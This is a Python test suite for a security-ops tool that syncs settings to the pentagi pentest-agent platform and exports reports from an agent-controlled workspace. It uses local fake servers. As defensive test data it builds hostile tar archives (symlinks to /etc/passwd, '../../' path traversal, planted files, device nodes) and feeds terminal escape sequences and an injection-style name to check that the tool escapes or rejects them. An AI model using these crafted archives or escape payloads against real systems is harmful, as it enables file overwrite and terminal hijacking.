"""Tests for bin/secops-flow.py (pentagi provider/template sync), the pentagi MCP bridge, and the shell
functional tests in tests/func/.

Run from the repo root:  python3 -m unittest discover -s tests -v
secops-flow and the bridge need `requests` (the host venv has it); without it those tests are skipped.
The pentagi API is a local fake on 127.0.0.1; the mcp package is stubbed. No network, no Docker.
"""
import contextlib
import functools
import importlib.util
import io
import json
import os
import shlex
import shutil
import stat
import subprocess
import sys
import tarfile
import tempfile
import threading
import types
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

REPO = Path(__file__).resolve().parent.parent
sys.dont_write_bytecode = True   # don't leave __pycache__ in scripts/, bin/, mcp/
try:
    import requests  # noqa: F401
    HAVE_REQUESTS = True
except ImportError:
    HAVE_REQUESTS = False

TOKEN = "placeholder-test-token"
NEEDS_REQUESTS = "requests isn't installed: run the suite with $SECOPS/venv/bin/python3"


def dead_proxy_env():
    """Proxy variables pointing at a closed local port: a client that honours them can't connect anywhere."""
    import socket
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    url = f"http://127.0.0.1:{port}"
    return {k: url for k in ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "http_proxy", "https_proxy", "all_proxy")}


def load(name, path, env):
    with mock.patch.dict(os.environ, env):
        spec = importlib.util.spec_from_file_location(name, path)
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
    return mod


# --------------------------------------------------------------------------- fake pentagi GraphQL
class FakePentagi:
    def __init__(self):
        self.providers, self.templates, self.next_id = [], [], 1
        self.full_query_ok, self.fail_names, self.auth_failures = True, set(), 0
        self.fail_message = "boom"
        self.templates_for_users_only = False

    def _id(self):
        self.next_id += 1
        return str(self.next_id)

    def graphql(self, q, v):
        if "settingsProviders" in q:
            if "agents{" in q and not self.full_query_ok:
                return {"errors": [{"message": "Cannot query field \"agents\""}]}
            rows = [dict(p) for p in self.providers] if "agents{" in q else \
                [{"id": p["id"], "name": p["name"]} for p in self.providers]
            return {"data": {"settingsProviders": {"userDefined": rows}}}
        if "createProvider" in q:
            if v["n"] in self.fail_names:
                return {"errors": [{"message": self.fail_message}]}
            self.providers.append({"id": self._id(), "name": v["n"], "type": v["t"], "agents": v["a"]})
            return {"data": {"createProvider": {"id": self.providers[-1]["id"]}}}
        if "updateProvider" in q:
            p = next(p for p in self.providers if p["id"] == v["id"])
            p["agents"] = v["a"]
            return {"data": {"updateProvider": {"id": p["id"]}}}
        if "deleteProvider" in q:
            self.providers = [p for p in self.providers if p["id"] != v["id"]]
            return {"data": {"deleteProvider": "success"}}
        if "flowTemplates" in q:
            if self.templates_for_users_only:          # pentagi: API tokens can't read templates
                return {"errors": [{"message": "not permitted"}]}
            return {"data": {"flowTemplates": [dict(t) for t in self.templates]}}
        if "createFlowTemplate" in q:
            self.templates.append({"id": self._id(), **v["i"]})
            return {"data": {"createFlowTemplate": {"id": self.templates[-1]["id"]}}}
        if "updateFlowTemplate" in q:
            t = next(t for t in self.templates if t["id"] == v["id"])
            t.update(v["i"])
            return {"data": {"updateFlowTemplate": {"id": t["id"]}}}
        return {"errors": [{"message": "unknown query"}]}


def serve(fake):
    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_POST(self):
            body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
            if self.headers.get("Authorization") != f"Bearer {TOKEN}":
                fake.auth_failures += 1
                self.send_response(401)
                self.end_headers()
                return
            out = json.dumps(fake.graphql(body["query"], body.get("variables") or {})).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(out)))
            self.end_headers()
            self.wfile.write(out)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


@unittest.skipUnless(HAVE_REQUESTS, NEEDS_REQUESTS)
class TestSecopsFlowSync(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.mkdtemp(prefix="secstack-flow-")
        cls.secops = Path(cls.tmp) / "sec-ops"
        cls.fake = FakePentagi()
        cls.srv = serve(cls.fake)
        url = f"http://127.0.0.1:{cls.srv.server_address[1]}/api/v1"
        cls.flow = load("secops_flow", REPO / "bin" / "secops-flow.py",
                        {"SECOPS": str(cls.secops), "PENTAGI_URL": url})

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()
        shutil.rmtree(cls.tmp, ignore_errors=True)

    def setUp(self):
        proxies = mock.patch.dict(os.environ, dead_proxy_env())    # a client that honours proxies fails here
        proxies.start()
        self.addCleanup(proxies.stop)
        for k in ("NO_PROXY", "no_proxy"):
            os.environ.pop(k, None)
        shutil.rmtree(self.secops, ignore_errors=True)
        (self.secops / "env").mkdir(parents=True)
        (self.secops / "env" / "pentagi-api-token").write_text(TOKEN + "\n")
        self.pdir = self.secops / "configs" / "pentagi-providers"
        self.tdir = self.secops / "configs" / "flow-templates"
        self.pdir.mkdir(parents=True)
        self.tdir.mkdir(parents=True)
        self.fake.providers, self.fake.templates = [], []
        self.fake.full_query_ok, self.fake.fail_names = True, set()

    def provider(self, fname, name, model="m1", reasoning=None):
        doc = {"name": name, "type": "ollama", "_generated_by": "scripts/plan.py",
               "default": {"model": model, "n": 1, "max_tokens": 16384, "reasoning": reasoning or {"mode": "off"}},
               "roles": {"adviser": {"model": model, "reasoning": None}}}
        (self.pdir / fname).write_text(json.dumps(doc))

    def run_sync(self, fn, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = fn(*args)
        return rc, out.getvalue() + err.getvalue()

    def backups(self, kind):
        return sorted((self.secops / "logs").glob(f"pentagi-{kind}-backup-*.json"))

    def test_loopback_session_ignores_proxies(self):
        self.assertFalse(self.flow.LOCAL.trust_env)

    def test_create_all_roles(self):
        self.provider("10-local-a.json", "local-a")
        rc, _ = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 0)
        agents = self.fake.providers[0]["agents"]
        self.assertEqual(set(agents), set(self.flow.ROLE_KEYS.values()))
        self.assertEqual(agents["pentester"]["reasoning"], {"mode": "off"})
        self.assertNotIn("reasoning", agents["adviser"])          # adviser keeps the model's default thinking
        self.assertEqual(agents["coder"]["maxTokens"], 16384)

    def test_create_only_never_touches_existing(self):
        self.fake.providers = [{"id": "1", "name": "local-a", "type": "ollama", "agents": {"tuned": True}}]
        self.provider("10-local-a.json", "local-a", model="new")
        self.provider("20-local-b.json", "local-b")
        rc, out = self.run_sync(self.flow.providers_sync, True)
        self.assertEqual(rc, 0, out)
        self.assertEqual(self.fake.providers[0]["agents"], {"tuned": True})
        self.assertEqual([p["name"] for p in self.fake.providers], ["local-a", "local-b"])
        self.assertEqual(self.backups("providers"), [])

    def test_update_backs_up_first(self):
        self.fake.providers = [{"id": "1", "name": "local-a", "type": "ollama", "agents": {"tuned": True}}]
        self.provider("10-local-a.json", "local-a", model="new")
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 0, out)
        self.assertEqual(self.fake.providers[0]["agents"]["simple"]["model"], "new")
        (b,) = self.backups("providers")
        self.assertEqual(stat.S_IMODE(b.stat().st_mode), 0o600)
        self.assertEqual(json.loads(b.read_text())[0]["agents"], {"tuned": True})

    def test_prune_only_removes_generated_names(self):
        self.fake.providers = [{"id": "1", "name": "local-gptoss20", "type": "ollama", "agents": {}},
                               {"id": "2", "name": "my-own", "type": "ollama", "agents": {}}]
        self.provider("10-local-a.json", "local-a")
        rc, out = self.run_sync(self.flow.providers_sync, True, True)
        self.assertEqual(rc, 0, out)
        self.assertEqual(sorted(p["name"] for p in self.fake.providers), ["local-a", "my-own"])
        self.assertEqual(len(self.backups("providers")), 1)

    def test_no_prune_when_a_file_failed(self):
        self.fake.providers = [{"id": "1", "name": "local-gptoss20", "type": "ollama", "agents": {}}]
        (self.pdir / "05-broken.json").write_text("{not json")
        self.provider("10-local-a.json", "local-a")
        rc, out = self.run_sync(self.flow.providers_sync, False, True)
        self.assertEqual(rc, 1)
        self.assertIn("not pruning", out)
        self.assertIn("local-gptoss20", [p["name"] for p in self.fake.providers])

    def test_prune_needs_a_backup(self):
        """A pentagi without the settings query can't be backed up, so --prune deletes nothing there."""
        self.fake.full_query_ok = False
        self.fake.providers = [{"id": "1", "name": "local-gptoss20", "type": "ollama", "agents": {}}]
        self.provider("10-local-a.json", "local-a")
        rc, out = self.run_sync(self.flow.providers_sync, True, True)
        self.assertEqual(rc, 1, out)
        self.assertEqual(sorted(p["name"] for p in self.fake.providers), ["local-a", "local-gptoss20"])
        self.assertEqual(self.backups("providers"), [])

    def test_a_number_too_big_fails_only_its_file(self):
        (self.pdir / "05-big.json").write_text('{"name": "local-big", "default": {"model": "m", "max_tokens": 1e999}}')
        self.provider("10-local-a.json", "local-a")
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 1)
        self.assertIn("05-big.json", out)
        self.assertEqual([p["name"] for p in self.fake.providers], ["local-a"])

    def test_pentagi_errors_are_printed_escaped(self):
        self.fake.fail_names, self.fake.fail_message = {"local-a"}, "no\x1b]52;c;ZXZpbA==\x07pe\x9b2J"
        self.provider("10-local-a.json", "local-a")
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 1)
        self.assertIn("no\\x1b]52;c;ZXZpbA==\\x07pe\\x9b2J", out)
        self.assertFalse({"\x1b", "\x07", "\x9b"} & set(out))

    def test_refused_token_stops_with_a_clean_error(self):
        (self.secops / "env" / "pentagi-api-token").write_text("another-valid-looking-token\n")
        self.provider("10-local-a.json", "local-a")
        err = io.StringIO()
        with mock.patch.object(sys, "argv", ["secops-flow", "providers-sync"]), contextlib.redirect_stderr(err), \
                contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(self.flow.main(), 2)
        self.assertIn("HTTP 401", err.getvalue())
        self.assertNotIn("another-valid-looking-token", err.getvalue())
        self.assertEqual(self.fake.providers, [])

    def test_bad_file_doesnt_stop_the_rest(self):
        (self.pdir / "05-broken.json").write_text("{not json")
        self.provider("06-bad-name.json", "evil name; drop")
        self.provider("10-local-a.json", "local-a")
        self.fake.fail_names = {"local-b"}
        self.provider("20-local-b.json", "local-b")
        self.provider("30-local-c.json", "local-c")
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 1)
        self.assertEqual([p["name"] for p in self.fake.providers], ["local-a", "local-c"])
        self.assertIn("05-broken.json", out)
        self.assertIn("local-b", out)

    def test_old_pentagi_without_settings_query(self):
        self.fake.full_query_ok = False
        self.fake.providers = [{"id": "1", "name": "local-a", "type": "ollama", "agents": {"tuned": True}}]
        self.provider("10-local-a.json", "local-a", model="new")
        self.provider("20-local-b.json", "local-b")
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 1)
        self.assertEqual(self.fake.providers[0]["agents"], {"tuned": True})   # no backup possible: no update
        self.assertIn("local-b", [p["name"] for p in self.fake.providers])

    def test_no_provider_files(self):
        rc, _ = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 1)

    def test_templates(self):
        (self.tdir / "10-a.md").write_text("# Alpha\nbody one\n")
        (self.tdir / "20-b.md").write_text("# Beta\nbody two\n")
        (self.tdir / "30-empty.md").write_text("# NoBody\n")
        rc, out = self.run_sync(self.flow.template_sync)
        self.assertEqual(rc, 1, out)                       # the empty one is reported
        self.assertEqual(sorted(t["title"] for t in self.fake.templates), ["Alpha", "Beta"])
        (self.tdir / "30-empty.md").unlink()
        (self.tdir / "10-a.md").write_text("# Alpha\nbody one, edited\n")
        rc, out = self.run_sync(self.flow.template_sync, True)
        self.assertEqual(rc, 0, out)
        self.assertEqual(next(t for t in self.fake.templates if t["title"] == "Alpha")["text"], "body one")
        rc, out = self.run_sync(self.flow.template_sync)
        self.assertEqual(rc, 0, out)
        self.assertEqual(next(t for t in self.fake.templates if t["title"] == "Alpha")["text"], "body one, edited")
        self.assertIn("same     Beta", out)
        self.assertEqual(len(self.backups("templates")), 1)

    def test_templates_refused_to_api_tokens(self):
        # The pinned pentagi serves flow templates to browser logins only: sync says so and exits 3 (setup
        # then asks for them in the UI), and the CLI prints no traceback for other GraphQL errors either.
        (self.tdir / "10-a.md").write_text("# Alpha\nbody one\n")
        self.fake.templates_for_users_only = True
        rc, out = self.run_sync(self.flow.template_sync, True)
        self.assertEqual(rc, 3, out)
        self.assertIn("doesn't let API tokens manage flow templates", out)
        self.assertEqual(self.fake.templates, [])
        err = io.StringIO()
        with mock.patch.object(sys, "argv", ["secops-flow", "template-sync", "--create-only"]), \
                contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(self.flow.main(), 3)
        self.assertNotIn("Traceback", err.getvalue())
        with mock.patch.object(self.flow, "template_sync", side_effect=RuntimeError("pentagi /graphql: boom")), \
                mock.patch.object(sys, "argv", ["secops-flow", "template-sync"]), contextlib.redirect_stderr(err):
            self.assertEqual(self.flow.main(), 2)
        self.assertIn("secops-flow: pentagi /graphql: boom", err.getvalue())

    def test_missing_token_is_a_clean_error(self):
        (self.secops / "env" / "pentagi-api-token").unlink()
        self.provider("10-local-a.json", "local-a")
        err = io.StringIO()
        with mock.patch.object(sys, "argv", ["secops-flow", "providers-sync"]), contextlib.redirect_stderr(err):
            self.assertEqual(self.flow.main(), 2)
        self.assertIn("no pentagi API token", err.getvalue())

    def test_generated_provider_files_sync_cleanly(self):
        """End to end: files written by plan.py are accepted by the sync."""
        spec = importlib.util.spec_from_file_location("plan_for_sync", REPO / "scripts" / "plan.py")
        with mock.patch.dict(os.environ, {"SECOPS": str(self.secops)}):
            plan = importlib.util.module_from_spec(spec)
            sys.modules["plan_for_sync"] = plan
            spec.loader.exec_module(plan)
        cat = plan.load_catalog()
        by_id = {x["id"]: x for x in cat}
        hw = plan.simulate(48, 12, 600)
        p = plan.compute_plan(hw)
        roles = plan.assign_roles([by_id["gpt-oss-20b"], by_id["qwen3.8-27b"], by_id["gemma4-26b"]])
        with contextlib.redirect_stdout(io.StringIO()):
            plan.write_outputs(hw, p, roles, plan.embed_model(cat))
        rc, out = self.run_sync(self.flow.providers_sync)
        self.assertEqual(rc, 0, out)
        names = [x["name"] for x in self.fake.providers]
        self.assertEqual(names[0], "local-gptoss20")
        self.assertIn("local-hybrid", names)
        gpt = self.fake.providers[0]["agents"]
        self.assertEqual(gpt["primaryAgent"]["reasoning"], {"effort": "low"})   # gpt-oss can't turn thinking off
        hybrid = next(x for x in self.fake.providers if x["name"] == "local-hybrid")["agents"]
        self.assertEqual(hybrid["adviser"]["model"], "qwen3.8-27b-abliterated")


def _entry(name, kind=tarfile.REGTYPE, data=b"", linkname=""):
    info = tarfile.TarInfo(name)
    info.type, info.linkname = kind, linkname
    info.mode = 0o644 if kind == tarfile.REGTYPE else 0o755
    if kind == tarfile.REGTYPE:
        info.size = len(data)
        return info, data
    return info, None


# A `docker cp` stand-in that streams a tar without storing it: arguments are name=size (file data is "0"s).
TAR_GEN = r'''
import sys, tarfile
out = sys.stdout.buffer
def head(name, kind, size=0):
    ti = tarfile.TarInfo(name)
    ti.type, ti.size = kind, size
    return ti.tobuf(format=tarfile.PAX_FORMAT)
out.write(head("workspace", tarfile.DIRTYPE))
block = b"0" * 65536
for spec in sys.argv[1:]:
    name, size = spec.rsplit("=", 1)
    size = left = int(size)
    out.write(head(name, tarfile.REGTYPE, size))
    while left:
        n = min(left, len(block))
        out.write(block[:n])
        left -= n
    out.write(b"\0" * (-size % 512))
out.write(b"\0" * 1024)
'''

# secops-flow's main() in a child process, for the SIGTERM tests: argv is the script, the docker, xattr and
# `secstack` stand-ins, then the command line. pentagi is faked: a finished flow without logs for report, a refused
# token for watch (so the watcher gives up and runs `secstack down`).
TERM_CHILD = r'''
import importlib.util, sys
spec = importlib.util.spec_from_file_location("secops_flow_term", sys.argv[1])
flow = importlib.util.module_from_spec(spec)
spec.loader.exec_module(flow)
flow.IS_MAC, flow.DOCKER, flow.XATTR, flow.SECSTACK = True, sys.argv[2], sys.argv[3], sys.argv[4]
flow.rows = lambda path, key: []
flow.notify = lambda title, text: None
cmd = sys.argv[5]
def api(method, path, **kw):
    if cmd == "watch":
        raise flow.ApiError("refused", 401)
    return {"title": "t", "status": "finished"}
flow.api = api
sys.argv = ["secops-flow"] + sys.argv[5:]
sys.exit(flow.main())
'''


def nvd_record(cve, status="Analyzed", desc="A flaw.", cpes=()):
    """An NVD CVE record. cpes: CPE strings (marked vulnerable) or (CPE, vulnerable) pairs, as in NVD's
    "running on" configurations, where the platform is listed with vulnerable false."""
    match = [{"criteria": c, "vulnerable": True} if isinstance(c, str) else {"criteria": c[0], "vulnerable": c[1]}
             for c in cpes]
    return {"id": cve, "vulnStatus": status, "published": "2021-12-10", "descriptions": [{"lang": "en", "value": desc}],
            "configurations": [{"nodes": [{"cpeMatch": match}]}]}


class FakeFlowLogs:
    """pentagi's flow endpoints for the report: /flows/7, and the msglogs/termlogs lists, newest first (ORDER BY
    id DESC), paged by page/pageSize, with the total counted before paging. A row's "text" may be an int: that
    many bytes of "A", streamed (never stored), the way pentagi keeps whole command outputs. Logs each request."""

    def __init__(self, logs):
        self.logs, self.calls = logs, []

    def serve(self):
        from urllib.parse import parse_qs, urlsplit
        fake = self

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                u = urlsplit(self.path)
                q = {k: v[0] for k, v in parse_qs(u.query).items()}
                key = u.path.rstrip("/").rsplit("/", 1)[-1]
                fake.calls.append((key, q))
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                if key not in fake.logs:
                    self.wfile.write(json.dumps({"status": "success", "data": {"id": 7, "status": "finished"}}).encode())
                    return
                rows, page, size = fake.logs[key], int(q.get("page", 1)), int(q.get("pageSize", 5))
                part = rows[(page - 1) * size:page * size]
                try:
                    self.wfile.write(b'{"status":"success","data":{"%s":[' % key.encode())
                    for n, row in enumerate(part):
                        head = json.dumps({k: v for k, v in row.items() if k != "text"})[:-1]
                        self.wfile.write((b"," if n else b"") + head.encode() + b',"text":"')
                        if isinstance(row.get("text"), int):
                            left = row["text"]
                            while left:
                                k = min(left, 65536)
                                self.wfile.write(b"A" * k)
                                left -= k
                        else:
                            self.wfile.write(json.dumps(row.get("text", ""))[1:-1].encode())
                        self.wfile.write(b'"}')
                    self.wfile.write(b'],"total":%d}}' % len(rows))
                except (BrokenPipeError, ConnectionResetError):
                    pass                              # the client stopped reading: that's the point
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        return srv


class FakeNvd:
    """Local stand-in for NVD's CVE API (also usable as the proxy in front of it): answers records, unknown IDs
    with totalResults 0, and canned (status, body) replies; logs (cveId, apiKey header, request target)."""

    def __init__(self):
        self.records, self.replies, self.calls = {}, {}, []

    def serve(self):
        from urllib.parse import parse_qs, urlsplit
        fake = self

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                cve = (parse_qs(urlsplit(self.path).query).get("cveId") or [""])[0]
                fake.calls.append((cve, self.headers.get("apiKey"), self.path))
                status, body = fake.replies.get(cve, (200, None))
                if body is None:
                    rec = fake.records.get(cve)
                    body = json.dumps({"totalResults": 1, "vulnerabilities": [{"cve": rec}]} if rec
                                      else {"totalResults": 0}).encode()
                self.send_response(status)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        return srv


@unittest.skipUnless(HAVE_REQUESTS, NEEDS_REQUESTS)
class TestSecopsFlowSafety(unittest.TestCase):
    """Report export from an agent-controlled workspace, the watcher's exits, NVD checks, URL and token checks.
    NVD is a local fake; HTTP(S)_PROXY point at a dead port, so a client that honours proxies fails."""

    def setUp(self):
        import time as real_time
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.t = Path(self.tmp.name).resolve()
        self.secops = self.t / "sec-ops"
        (self.secops / "env").mkdir(parents=True)
        (self.secops / "logs").mkdir()
        (self.secops / "env" / "pentagi-api-token").write_text(TOKEN + "\n")
        env = mock.patch.dict(os.environ, dead_proxy_env())
        env.start()
        self.addCleanup(env.stop)
        for k in ("NO_PROXY", "no_proxy", "SECSTACK_NVD_PROXY"):
            os.environ.pop(k, None)
        self.flow = load("secops_flow_safety", REPO / "bin" / "secops-flow.py",
                         {"SECOPS": str(self.secops), "PENTAGI_URL": "https://127.0.0.1:8443/api/v1"})
        self.nvd = FakeNvd()
        srv = self.nvd.serve()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        for k, v in {"NVD_URL": f"http://127.0.0.1:{srv.server_address[1]}/rest/json/cves/2.0", "IS_MAC": False,
                     "time": types.SimpleNamespace(time=real_time.time, monotonic=real_time.monotonic,
                                                  sleep=lambda s: None)}.items():
            p = mock.patch.object(self.flow, k, v)
            p.start()
            self.addCleanup(p.stop)
        self.victim = self.t / "victim.txt"
        self.victim.write_text("keep")
        self.victim.chmod(0o644)
        self.calls = self.t / "docker-calls"

    # ------------------------------------------------------------ docker stand-ins
    def stub(self, payload, inspect="exit 0"):
        """A docker stand-in: logs its arguments, runs `inspect` for inspect (yes, by default), payload for `cp`."""
        stub = self.t / "docker"
        stub.write_text("#!/bin/sh\n"
                        f"printf '%s\\n' \"$*\" >> {shlex.quote(str(self.calls))}\n"
                        f"[ \"$1\" = inspect ] && {{ {inspect}; }}\n" + payload + "\n")
        stub.chmod(0o755)
        return str(stub)

    def docker_calls(self):
        return [line.split(" ") for line in self.calls.read_text().splitlines()] if self.calls.exists() else []

    def tar_docker(self, members, then="", cut=None, name="ws.tar"):
        """A docker whose `cp` streams a tar of members (cut after `cut` bytes), then runs `then`."""
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT, encoding="utf-8",
                          errors="surrogateescape") as tar:
            for info, data in members:
                tar.addfile(info, io.BytesIO(data) if data is not None else None)
        path = self.t / name
        path.write_bytes(buf.getvalue()[:cut] if cut else buf.getvalue())
        return self.stub(f"cat {shlex.quote(str(path))}{then}" if then else f"exec cat {shlex.quote(str(path))}")

    def gen_docker(self, *specs):
        gen = self.t / "gen.py"
        gen.write_text(TAR_GEN)
        return self.stub(f"exec {shlex.quote(sys.executable)} -I {shlex.quote(str(gen))} " + " ".join(specs))

    def hostile(self, outside):
        return [_entry("workspace", tarfile.DIRTYPE),
                _entry("workspace/REPORT.md", data=b"# Report\nfound things\n"),
                _entry("workspace/notes", tarfile.DIRTYPE),
                _entry("workspace/notes/scan.txt", data=b"nmap output"),
                _entry("workspace/passwd", tarfile.SYMTYPE, linkname="/etc/passwd"),
                _entry("workspace/outside", tarfile.SYMTYPE, linkname=str(self.victim)),
                _entry("workspace/hard", tarfile.LNKTYPE, linkname="workspace/REPORT.md"),
                _entry("workspace/../../escape.txt", data=b"x"),
                _entry(outside, data=b"x"),
                _entry("SUMMARY.md", data=b"planted"),                       # not under workspace/
                _entry("workspace/dev", tarfile.CHRTYPE),
                _entry("workspace/notes/scan.txt/deeper", data=b"x")]     # a file used as a folder

    def report(self, docker, msgs=(), flow=None, expect=None, shots=None, render=True):
        f = self.flow
        # pentagi's screenshots: none unless the test brings its own (the real call would go to pentagi)
        shots = shots or (lambda fid, dest: ([], []))
        with mock.patch.object(f, "DOCKER", docker), \
                mock.patch.object(f, "api", lambda *a, **k: dict(flow or {"title": "t", "status": "finished"})), \
                mock.patch.object(f, "rows", lambda path, key: [dict(m) for m in msgs] if key == "msglogs" else []), \
                mock.patch.object(f, "copy_screenshots", shots), \
                contextlib.redirect_stdout(io.StringIO()) as out:
            res = f.report(7, expect, render=render)
        return res, out.getvalue()

    # ------------------------------------------------------------ screenshots
    def serve_shots(self, listing, files):
        """pentagi's screenshot endpoints: the list (listing, as is) and /<id>/file (files[id], bytes)."""
        calls, queries = [], []
        self.shot_queries = queries

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                path = self.path.split("?")[0].rstrip("/")
                calls.append(path)
                if path.endswith("/screenshots"):
                    queries.append(self.path)
                if path.endswith("/screenshots"):
                    body = json.dumps({"status": "success", "data": listing}).encode()
                else:
                    sid = int(path.split("/")[-2])
                    body = files.get(sid)
                    if body is None:
                        self.send_response(404)
                        self.end_headers()
                        return
                self.send_response(200)
                self.end_headers()
                self.wfile.write(body)
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        p = mock.patch.object(self.flow, "BASE", f"http://127.0.0.1:{srv.server_address[1]}/api/v1")
        p.start()
        self.addCleanup(p.stop)
        return calls

    PNG = b"\x89PNG\r\n\x1a\n" + b"x" * 100

    def test_screenshots_are_copied_by_id_png_only_within_limits(self):
        rows = [{"id": 9, "url": "http://172.30.0.10/\x1b]52;c;evil\x07", "created_at": "t9"},
                {"id": 3, "url": "http://172.30.0.11:3000/", "created_at": "t3"},
                {"id": 3, "url": "dup"}, {"id": "4", "url": "string id"}, {"id": True}, {"id": -1}, {"id": 5},
                {"id": 6}, {"id": 7}, "not a row"]
        files = {9: self.PNG, 3: self.PNG + b"y", 5: b"<html>not an image", 6: self.PNG * 100}
        calls = self.serve_shots({"screenshots": rows, "total": 12}, files)
        dest = self.t / "shots"
        dest.mkdir()
        with mock.patch.object(self.flow, "SHOT_MAX_FILE", 1000):
            shots, notes = self.flow.copy_screenshots(7, dest)
        # whole-number ids only, each once, oldest first; names from the id, never from pentagi's text
        self.assertEqual([x.name for x in shots], ["shot-000003.png", "shot-000009.png"])
        self.assertEqual(sorted(os.listdir(dest)), ["shot-000003.png", "shot-000009.png"])
        self.assertEqual((dest / "shot-000009.png").read_bytes(), self.PNG)
        self.assertEqual(stat.S_IMODE((dest / "shot-000009.png").stat().st_mode), 0o600)
        self.assertEqual([c.rsplit("/", 2)[-2] for c in calls[1:]], ["3", "5", "6", "7", "9"])
        # pentagi lists newest first unless asked: the oldest are asked for
        from urllib.parse import parse_qs, urlsplit
        q = parse_qs(urlsplit(self.shot_queries[0]).query)
        self.assertEqual(json.loads(q["sort[]"][0]), {"prop": "id", "order": "ascending"})
        joined = "\n".join(notes)
        for want in ("pentagi has 12 screenshots", "screenshot 5: not a PNG", "screenshot 6: too large",
                     "screenshot 7: not copied"):
            self.assertIn(want, joined)
        # in SUMMARY.md the URLs are agent text: escaped, in a code block; images go by secstack's names
        md = "\n".join(self.flow._shot_lines(self.t, shots, notes, [], [], []))
        self.assertNotIn("\x1b", md)
        self.assertIn("\\x1b]52;c;evil\\x07", md)
        self.assertIn("![shot-000009.png](screenshots/shot-000009.png)", md)

    def test_screenshot_limits_and_failures_are_notes(self):
        rows = [{"id": n} for n in range(1, 6)]
        self.serve_shots({"screenshots": rows, "total": 5}, {n: self.PNG for n in range(1, 6)})
        dest = self.t / "shots"
        dest.mkdir()
        with mock.patch.object(self.flow, "SHOT_MAX_TOTAL", 2 * len(self.PNG)):
            shots, notes = self.flow.copy_screenshots(7, dest)
        self.assertEqual(len(shots), 2)
        self.assertIn("3 screenshots not copied", "\n".join(notes))
        # the total runs out in the middle of a file: that's the total, not a file too large
        for f in os.listdir(dest):
            os.unlink(dest / f)
        with mock.patch.object(self.flow, "SHOT_MAX_TOTAL", 2 * len(self.PNG) + 10):
            shots, notes = self.flow.copy_screenshots(7, dest)
        self.assertEqual(len(shots), 2)
        self.assertNotIn("too large", "\n".join(notes))
        self.assertIn("3 screenshots not copied", "\n".join(notes))
        # pentagi down: a note, not an exception
        with mock.patch.object(self.flow, "BASE", "http://127.0.0.1:9/api/v1"):
            shots, notes = self.flow.copy_screenshots(7, dest)
        self.assertEqual(shots, [])
        self.assertIn("screenshot list couldn't be read", notes[0])

    def render_docker(self, members, run="png"):
        """A docker that streams members for `cp`, and for `run` logs the page it was given and writes a PNG
        (run="png"), nothing ("none"), sleeps ("hang") or says the image is missing ("noimage")."""
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as tar:
            for info, data in members:
                tar.addfile(info, io.BytesIO(data) if data is not None else None)
        tar_path = self.t / "ws.tar"
        tar_path.write_bytes(buf.getvalue())
        seen = shlex.quote(str(self.t / "seen-pages"))
        act = {"png": "printf '\\211PNG\\r\\n\\032\\nimg' > \"$o/page.png\"; exit 0",
               "none": "exit 0", "hang": "sleep 5; exit 0",
               "noimage": "echo 'Unable to find image: No such image' >&2; exit 125"}[run]
        return self.stub(f"""if [ "$1" = run ]; then
  for a; do case "$a" in *:/in:ro) i=${{a%:/in:ro}};; *:/out) o=${{a%:/out}};; esac; done
  cat "$i/page.html" >> {seen}; echo >> {seen}
  {act}
fi
[ "$1" = rm ] && exit 0
exec cat {shlex.quote(str(tar_path))}""")

    def test_report_draws_saved_pages_offline_and_shows_screenshots(self):
        members = [_entry("workspace", tarfile.DIRTYPE), _entry("workspace/evidence", tarfile.DIRTYPE),
                   _entry("workspace/zz.html", data=b"<p>second</p>"),
                   _entry("workspace/evidence/sqli.html", data=b"<p>users table</p>"),
                   _entry("workspace/evidence/xss (1).png", data=b"\x89PNG agent's"),
                   _entry("workspace/evidence/big.htm", data=b"x" * 2000)]

        def shots(fid, dest):
            (dest / "shot-000001.png").write_bytes(self.PNG)
            return [self.flow.Shot("shot-000001.png", "http://172.30.0.10/", "t", len(self.PNG))], []
        xattr, log = self.xattr_stub()
